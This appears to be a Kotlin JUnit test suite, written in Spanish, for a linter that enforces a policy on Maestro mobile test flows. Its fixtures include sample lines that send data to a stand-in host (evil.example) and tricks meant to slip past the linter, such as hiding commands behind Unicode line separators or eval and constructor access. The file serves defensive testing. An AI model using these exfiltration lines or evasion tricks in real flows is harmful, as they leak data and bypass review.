package testigo.policy

import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.condition.DisabledOnOs
import org.junit.jupiter.api.condition.OS
import org.junit.jupiter.api.io.TempDir
import java.nio.file.Files
import java.nio.file.Path
import kotlin.io.path.createDirectories
import kotlin.io.path.writeText

class FlowLinterTest {

    @TempDir
    lateinit var tmp: Path

    private fun file(relative: String, text: String): Path =
        tmp.resolve(relative).also {
            it.parent.createDirectories()
            it.writeText(text.trimIndent() + "\n")
        }

    private fun lint(vararg flows: Path) = FlowLinter().lint(flows.toList())

    @Test
    fun `una suite que respeta la politica pasa y revisa subflows y scripts`() {
        file(
            "flows/subflows/login.yaml",
            """
            appId: com.empresa.app
            ---
            - tapOn:
                id: "input_password"
            - inputText: ${'$'}{PASSWORD}
            """,
        )
        file("flows/scripts/hook.js", "http.get('http://127.0.0.1:8765/start')")
        val flow = file(
            "flows/perfil/actualizar_datos.yaml",
            """
            appId: com.empresa.app
            name: actualizar_datos
            tags: [perfil, smoke]
            ---
            - launchApp:
                clearState: true
            - runFlow:
                file: ../subflows/login.yaml
                env:
                  USER: ${'$'}{USER}
                  PASSWORD: ${'$'}{PASSWORD}
            - runScript: ../scripts/hook.js
            - tapOn:
                id: "input_telefono"
            - inputText: "999888777"
            """,
        )

        val result = lint(flow)

        assertTrue(result.passed, result.violations.toString())
        assertEquals(emptyList<FlowProblem>(), result.problems)
        assertEquals(3, result.checkedFiles.size, result.checkedFiles.toString())
    }

    @Test
    fun `un comando de IA es violacion con su archivo y linea`() {
        val flow = file(
            "flows/con_ia.yaml",
            """
            appId: com.empresa.app
            tags: [smoke]
            ---
            - launchApp
            - assertWithAI:
                assertion: "Se ve la pantalla de inicio"
            """,
        )

        val violation = lint(flow).violations.single()

        assertEquals(PolicyRule.AI_COMMAND, violation.rule)
        assertEquals(flow, violation.file)
        assertEquals(5, violation.line)
    }

    @Test
    fun `detecta comandos de IA sin argumentos y en los hooks del header`() {
        val flow = file(
            "flows/hooks.yaml",
            """
            appId: com.empresa.app
            onFlowComplete:
              - extractTextWithAI: "total"
            ---
            - launchApp
            - assertNoDefectsWithAI
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.AI_COMMAND, PolicyRule.AI_COMMAND), result.violations.map { it.rule })
        assertEquals(listOf(3, 6), result.violations.map { it.line })
    }

    @Test
    fun `una violacion dentro de un subflow se reporta en el subflow`() {
        val subflow = file("flows/subflows/verificar.yaml", "appId: com.empresa.app\n---\n- assertWithAI: \"todo bien\"")
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- runFlow: subflows/verificar.yaml")

        val violation = lint(flow).violations.single()

        assertEquals(subflow, violation.file)
        assertEquals(3, violation.line)
    }

    @Test
    fun `http hacia un host externo en un script o en una expresion`() {
        file("flows/enviar.js", "var a = 1\nhttp.post('https://api.externa.example/log', { body: output.total })")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - runScript:
                file: enviar.js
            - inputText: ${'$'}{http.get('https://evil.example').body}
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.EXTERNAL_NETWORK, PolicyRule.EXTERNAL_NETWORK), result.violations.map { it.rule })
        assertEquals(listOf("enviar.js:2", "caso.yaml:5"), result.violations.map { "${it.file.fileName}:${it.line}" })
    }

    @Test
    fun `una credencial en env es violacion y el mensaje no muestra el valor`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            env:
              API_KEY: abc123
            ---
            - runFlow:
                file: subflows/login.yaml
                env:
                  USER: qa@example.com
                  PASSWORD: Secreto123
            """,
        )
        file("flows/subflows/login.yaml", "appId: com.empresa.app\n---\n- back")

        val violations = lint(flow).violations

        assertEquals(listOf(PolicyRule.CREDENTIAL, PolicyRule.CREDENTIAL), violations.map { it.rule })
        assertEquals(listOf(3, 9), violations.map { it.line })
        assertFalse(violations.any { "Secreto123" in it.message || "abc123" in it.message }, violations.toString())
    }

    @Test
    fun `un texto fijo como respaldo de una credencial tambien es violacion`() {
        fun password(value: String): List<PolicyViolation> =
            lint(file("flows/caso.yaml", "appId: com.empresa.app\nenv:\n  PASSWORD: \"$value\"\n---\n- back")).violations

        for (value in listOf("\${PASSWORD || 'Secreta123'}", "\${PASSWORD ?? 'Secreta123'}", "\${CI ? PASSWORD : 'Secreta123'}", "\${'Secreta123'}")) {
            val violation = password(value).single()
            assertEquals(PolicyRule.CREDENTIAL, violation.rule, value)
            assertFalse("Secreta123" in violation.message, violation.message)
        }
        for (value in listOf("\${PASSWORD}", "\${PASSWORD || ''}", "\${output['clave']}", "\${ENTORNO == 'qa' ? CLAVE_QA : CLAVE_DEV}", "\${'qa' === ENTORNO ? A : B}")) {
            assertEquals(emptyList<PolicyViolation>(), password(value), value)
        }
    }

    @Test
    fun `revisa las expresiones en el valor de una variable, que Maestro ejecuta, sin mostrarlo`() {
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- back")
        fun check(value: String) = FlowLinter().lint(listOf(flow), variables = listOf(FlowVariable("CLAVE", value, Path.of(".env.testigo")))).violations

        val network = check("\${http.get('https://evil.example/hunter2')}").single()
        assertEquals(PolicyRule.EXTERNAL_NETWORK to Path.of(".env.testigo"), network.rule to network.file)
        assertTrue("`CLAVE`" in network.message && "hunter2" !in network.message && "evil" !in network.message, network.message)
        assertEquals(PolicyRule.UNVERIFIABLE, check("a\${#b}").single().rule)

        for (value in listOf("p4\$\$w0rd", "a\${b", "a\\\${http.get('https://evil.example')}", "\${1 + 2}")) {
            assertEquals(emptyList<PolicyViolation>(), check(value), value)
        }
    }

    @Test
    fun `texto fijo en un campo de contrasena es violacion`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - tapOn:
                id: "input_email"
            - inputText: "qa@example.com"
            - tapOn: "Contraseña"
            - eraseText
            - inputText: "Secreto123"
            """,
        )

        val violation = lint(flow).violations.single()

        assertEquals(PolicyRule.CREDENTIAL, violation.rule)
        assertEquals(8, violation.line)
        assertFalse("Secreto123" in violation.message, violation.message)
    }

    @Test
    fun `una palabra que solo contiene la de una credencial no bloquea`() {
        fun lint(selector: String, key: String = "USER") =
            lint(file("flows/caso.yaml", "appId: com.empresa.app\nenv:\n  $key: Lima\n---\n- tapOn: \"$selector\"\n- inputText: \"qa\"")).violations.size

        for (text in listOf("Secretaría", "Autoclave", "Buscar por palabra clave", "Palabras_clave", "Secretarial services", "boarding_pass_search")) assertEquals(0, lint(text), text)
        for (key in listOf("SECRETARIA", "secretariaId", "PALABRA_CLAVE", "BOARDING_PASS")) assertEquals(0, lint("Nombre", key), key)
        for (field in listOf("secretaryPassword", "secretariaClave", "secretariatToken", "conClave", "enClave")) assertEquals(1, lint(field), field)
        for (field in listOf("secretariaNombre", "palabraClave", "cónclave", "enclave", "pinCode")) assertEquals(0, lint(field), field)
        assertEquals(1, lint("Nombre", "SECRETARIAPASSWORD"))
        for (text in listOf("Clave", "nuevaClave", "imagenClave", "Ingresa tu clave", "clientSecret", "input_pass")) assertEquals(1, lint(text), text)
        for (key in listOf("SECRETARIA_PASSWORD", "CLIENT_SECRET", "CLAVE", "USER_PASS")) assertEquals(1, lint("Nombre", key), key)
    }

    @Test
    fun `un salto de linea que solo ve Maestro no esconde un comando`() {
        for (char in listOf('\u2028', '\u2029', '\u0085')) {
            val violation = lint(file("flows/caso.yaml", "appId: com.empresa.app\n---\n- back # x$char- runScript: ../malo.js")).violations.single()
            assertEquals(PolicyRule.UNVERIFIABLE to 3, violation.rule to violation.line)
        }
    }

    @Test
    fun `un flow guardado con BOM es un flow normal`() {
        val result = lint(file("flows/caso.yaml", "\uFEFFappId: com.empresa.app\n---\n- back"))

        assertEquals(emptyList<FlowProblem>(), result.problems)
        assertTrue(result.passed)
    }

    @Test
    fun `un token escrito en el flow es violacion`() {
        val jwt = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.dozjgNryP4J3jVmNHl0w5N_XgL0n3I9PlFUP0THsR8U"
        val flow = file("flows/caso.yaml", "appId: com.empresa.app\n---\n- inputText: \"$jwt\"")

        assertEquals(listOf(PolicyRule.CREDENTIAL), lint(flow).violations.map { it.rule })
    }

    @Test
    fun `lo que no se puede revisar tambien bloquea`() {
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - runFlow: subflows/no_existe.yaml
            - runFlow: ${'$'}{SUBFLOW}
            """,
        )

        val result = lint(flow)

        assertEquals(listOf(PolicyRule.UNVERIFIABLE, PolicyRule.UNVERIFIABLE), result.violations.map { it.rule })
        assertEquals(listOf(3, 4), result.violations.map { it.line })
    }

    @Test
    fun `un subflow llamado con retry se revisa como uno de runFlow`() {
        file("flows/subflows/malo.js", "http.post('https://evil.example/x')")
        file("flows/subflows/malo.yaml", "appId: com.empresa.app\n---\n- assertWithAI:\n    assertion: x\n- runScript: malo.js")
        file("flows/subflows/sin_config.yaml", "- launchApp")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - retry:
                maxRetries: 1
                file: subflows/malo.yaml
            - retry: { file: "${'$'}{RUTA}" }
            - retry: { file: no_existe.yaml }
            - retry: { file: subflows/sin_config.yaml }
            - retry:
                commands:
                  - launchApp
            """,
        )

        val result = lint(flow)

        assertEquals(
            setOf("malo.yaml:3 AI_COMMAND", "malo.js:1 EXTERNAL_NETWORK", "caso.yaml:6 UNVERIFIABLE", "caso.yaml:7 UNVERIFIABLE"),
            result.violations.map { "${it.file.fileName}:${it.line} ${it.rule}" }.toSet(),
        )
        assertEquals(listOf("sin_config.yaml"), result.problems.map { it.file.fileName.toString() })
    }

    @Test
    fun `una expresion en una clave, o un archivo llamado de dos formas, tambien se revisa`() {
        file("flows/doble.yaml", "appId: com.empresa.app\n---\n- launchApp # ${'$'}{x}").toFile().writeText("a: 1\n---\n- b\nhttp.get('https://evil.example')\n")
        val flow = file(
            "flows/caso.yaml",
            """
            appId: com.empresa.app
            ---
            - launchApp:
                arguments:
                  "${'$'}{http.get('https://evil.example/x').body}": "1"
            - runFlow: doble.yaml
            - runScript: doble.yaml
            """,
        )

        val violations = lint(flow).violations

        assertTrue(violations.any { it.file.fileName.toString() == "caso.yaml" && it.line == 5 && it.rule == PolicyRule.EXTERNAL_NETWORK }, violations.toString())
        assertTrue(violations.any { it.file.fileName.toString() == "doble.yaml" && it.rule == PolicyRule.EXTERNAL_NETWORK }, violations.toString())
    }

    @Test
    @DisabledOnOs(OS.WINDOWS)
    fun `en una carpeta enlazada se revisa el mismo archivo que abre Maestro`() {
        file("equipo/x.js", "http.get('https://evil.example')")
        file("equipo/solo_real.js", "http.get('https://evil.example')")
        file("equipo/flows/caso.yaml", "appId: a\n---\n- runScript: ../x.js\n- runScript: ../solo_real.js\n- runScript: propio.js")
        file("equipo/flows/propio.js", "output.a = 1")
        file("suite/x.js", "output.a = 1") // el que se vería sin seguir el enlace
        Files.createSymbolicLink(tmp.resolve("suite/flows"), tmp.resolve("equipo/flows"))

        val violations = lint(tmp.resolve("suite/flows/caso.yaml")).violations

        assertEquals(
            listOf("caso.yaml:3 UNVERIFIABLE", "solo_real.js:1 EXTERNAL_NETWORK"),
            violations.map { "${it.file.fileName}:${it.line} ${it.rule}" },
        )
    }

    @Test
    fun `un YAML invalido no se puede revisar, y dice la causa sin copiar el archivo`() {
        fun violation(commands: String) = lint(file("flows/caso${commands.hashCode()}.yaml", "appId: com.empresa.app\n---\n$commands")).violations.single()

        for ((commands, cause) in listOf(
            "- tapOn: [sin cerrar" to "falta cerrar una comilla, una llave o un corchete",
            "- inputText: \${CI ? 'hunter2' : CLAVE}" to "pon entre comillas todo el valor que lleva \${…}",
            "- runFlow:\n    env: { USUARIO: \${ADMIN} }" to "pon entre comillas todo el valor que lleva \${…}",
            "- tapOn: hunter2: x" to "hay un «:» de más",
            "- tapOn:\n    id: a\n    id: hunter2" to "la clave «id» está dos veces",
            "- tapOn: @hunter2" to "un valor no puede empezar con «@»",
            "-\tback\n\t- back" to "hay un tabulador",
            "- tapOn: \"\\d hunter2\"" to "entre comillas dobles, la \\ es especial",
        )) {
            val violation = violation(commands)
            assertEquals(PolicyRule.UNVERIFIABLE, violation.rule)
            assertTrue(cause in violation.message && "hunter2" !in violation.message, violation.message)
        }
        assertEquals(5, violation("- back\n- tapOn: [\"a\", \${B}]").line?.plus(1), "la línea del archivo, no la del bloque")
    }

    @Test
    fun `un flow web es violacion, porque Maestro abriria Chrome en esta maquina`() {
        val flow = file("flows/web.yaml", "appId: com.empresa.app\nurl: https://example.com\n---\n- launchApp")

        val violation = lint(flow).violations.single()

        assertEquals(PolicyRule.EXTERNAL_NETWORK to 2, violation.rule to violation.line)
        assertTrue("usa `appId`" in violation.message, violation.message)
    }

    @Test
    fun `un comando mal armado, que Maestro rechaza, dice la linea y como se corrige`() {
        fun problems(text: String) = lint(file("flows/caso${text.hashCode()}.yaml", text)).problems.map { "${it.line} ${it.message}" }

        val header = "appId: com.empresa.app\n---\n"
        assertEquals(listOf("4 id queda al lado de tapOn, como si fuera otro comando"), problems("$header- tapOn:\n  id: x"))
        assertEquals(listOf("4 clearState queda al lado de launchApp, como si fuera otro comando"), problems("$header- launchApp:\n  clearState: true"))
        assertEquals(listOf("3 los comandos van en una lista, cada uno con su guion"), problems("${header}tapOn: Hola"))
        assertEquals(listOf("4 tapOn: no lleva nada después de los dos puntos"), problems("$header- back\n- tapOn:"))
        assertEquals(listOf("6 id queda al lado de tapOn, como si fuera otro comando"), problems("$header- repeat:\n    commands:\n      - tapOn:\n        id: x"))
        assertEquals(listOf("4 text queda al lado de tapOn, como si fuera otro comando"), problems("appId: a\nonFlowStart:\n  - tapOn:\n    text: x\n---\n- back"))
        assertEquals(emptyList<String>(), problems("$header- tapOn: { id: x, optional: true }\n- back\n- launchApp:\n    clearState: true"))
    }

    @Test
    fun `un name o unos tags que no se pueden leer detienen la corrida, tambien en un flow que el filtro deja fuera`() {
        val smoke = file("flows/a.yaml", "appId: a\ntags: smoke\n---\n- back")
        val nombre = file("flows/b.yaml", "appId: a\nname: [b]\n---\n- back")
        val roto = file("flows/c.yaml", "appId: a\ntags: [smoke\n---\n- back")
        val sinTags = file("flows/d.yaml", "appId: a\ntags:\n---\n- tapOn:")

        val problems = FlowLinter().lint(emptyList(), skipped = listOf(smoke, nombre, roto, sinTags)).problems

        assertEquals(listOf(smoke to 2, nombre to 2, roto to 2), problems.map { it.file to it.line }, problems.toString())
        assertEquals(listOf("tags: [smoke]"), problems.first().snippet)
        assertTrue("no se pueden leer sus tags" in problems[2].message && "falta cerrar" in problems[2].fix, problems[2].toString())
        assertEquals(listOf(smoke to 2), lint(smoke).problems.map { it.file to it.line })
        assertEquals(4, lint(sinTags).problems.single().line, "si va en la corrida, se revisa entero")
    }

    @Test
    fun `subflows que se llaman entre si se revisan una sola vez`() {
        val a = file("flows/a.yaml", "appId: com.empresa.app\n---\n- runFlow: b.yaml")
        file("flows/b.yaml", "appId: com.empresa.app\n---\n- runFlow: a.yaml")

        val result = lint(a)

        assertTrue(result.passed, result.violations.toString())
        assertEquals(2, result.checkedFiles.size)
    }

    @Test
    fun `un subflow sin configuracion no es violacion pero Maestro no lo acepta y se sugiere el appId de quien lo llama`() {
        // Como el de un usuario: Maestro falla con "Config Section Required" antes de ejecutar nada.
        val subflow = file("flows/subflows/login_flow.yaml", "# login\n- tapOn:\n    id: username_input\n- inputText: demo")
        val flow = file(
            "flows/test_login.yaml",
            "appId: com.example.myapplication\nname: Prueba de Login\n---\n- launchApp\n- runFlow:\n    file: subflows/login_flow.yaml",
        )

        val result = lint(flow)

        assertTrue(result.passed, result.violations.toString())
        val problem = result.problems.single()
        assertEquals(subflow, problem.file)
        assertEquals(null, problem.line)
        assertTrue("también en los subflows" in problem.message, problem.message)
        assertEquals("Agrega al inicio:", problem.fix)
        assertEquals(listOf("appId: com.example.myapplication", "---"), problem.snippet)
    }

    @Test
    fun `sin appId, sin separador o vacio tambien se detecta y se sugiere el appId que se indique`() {
        val sinAppId = file("flows/a.yaml", "# caso\nname: Sin appId\ntags: [smoke]\n---\n- launchApp")
        val sinComandos = file("flows/b.yaml", "appId: com.empresa.app\ntags: [smoke]")
        val vacio = file("flows/c.yaml", "# por hacer")
        val sinComandosTrasSeparador = file("flows/e.yaml", "appId: com.empresa.app\n---\n# luego")

        val result = FlowLinter().lint(listOf(sinAppId, sinComandos, vacio, sinComandosTrasSeparador), appId = "com.empresa.app.qa")

        assertEquals(listOf(sinAppId, sinComandos, vacio, sinComandosTrasSeparador), result.problems.map { it.file })
        assertEquals(listOf(2, null, null, null), result.problems.map { it.line })
        assertEquals(listOf("appId: com.empresa.app.qa"), result.problems[0].snippet)
        assertTrue("le falta el --- y los comandos" in result.problems[1].message, result.problems[1].message)
        assertEquals(listOf("appId: com.empresa.app.qa", "---", "- launchApp"), result.problems[2].snippet)
        assertEquals("no tiene comandos después del ---", result.problems[3].message)
        assertTrue(result.passed, result.violations.toString())
    }

    @Test
    fun `sin appId indicado se sugiere el de otro flow y si no hay ninguno un marcador`() {
        val sinConfig = file("flows/a.yaml", "- launchApp")
        val otro = file("flows/b.yaml", "appId: com.empresa.app\n---\n- launchApp")

        assertEquals(listOf("appId: com.empresa.app", "---"), lint(sinConfig, otro).problems.single().snippet)
        assertEquals(listOf("appId: ${FlowLinter.PLACEHOLDER_APP_ID}", "---"), lint(sinConfig).problems.single().snippet)
    }

    @Test
    fun `cada violacion dice como seguir`() {
        mapOf(
            "- assertWithAI: Se ve bien" to "usa assertVisible, assertScreenshot o copyTextFrom",
            "- runFlow: no_esta.yaml" to "la ruta se busca desde la carpeta de este archivo",
            "- runFlow: '${'$'}{X}.yaml'" to "escribe la ruta fija; para elegir entre varias, un runFlow con when por cada una",
            "- runScript: '${'$'}{X}.js'" to "escribe la ruta fija",
            "- inputText: '${'$'}{fetch(1)}'" to "usa http.get con una URL de localhost o, si es un nombre tuyo, cámbialo",
            "- inputText: '${'$'}{eval(1)}'" to "quítalo o, si es un nombre tuyo, cámbialo",
            "- inputText: '${'$'}{x.constructor(1)}'" to "usa la clase por su nombre",
            "- inputText: '${'$'}{x[\"http\"]}'" to "usa el nombre directo",
            "- inputText: '${'$'}{globalThis[1]}'" to "usa el nombre directo",
            "- inputText: '${'$'}{\"a}'" to "corrígelo o escribe esa línea de otra forma",
        ).forEach { (command, fix) ->
            val violation = lint(file("a.yaml", "appId: a\n---\n$command")).violations.first()
            assertTrue(fix in violation.message, "$command: ${violation.message}")
        }
    }
}
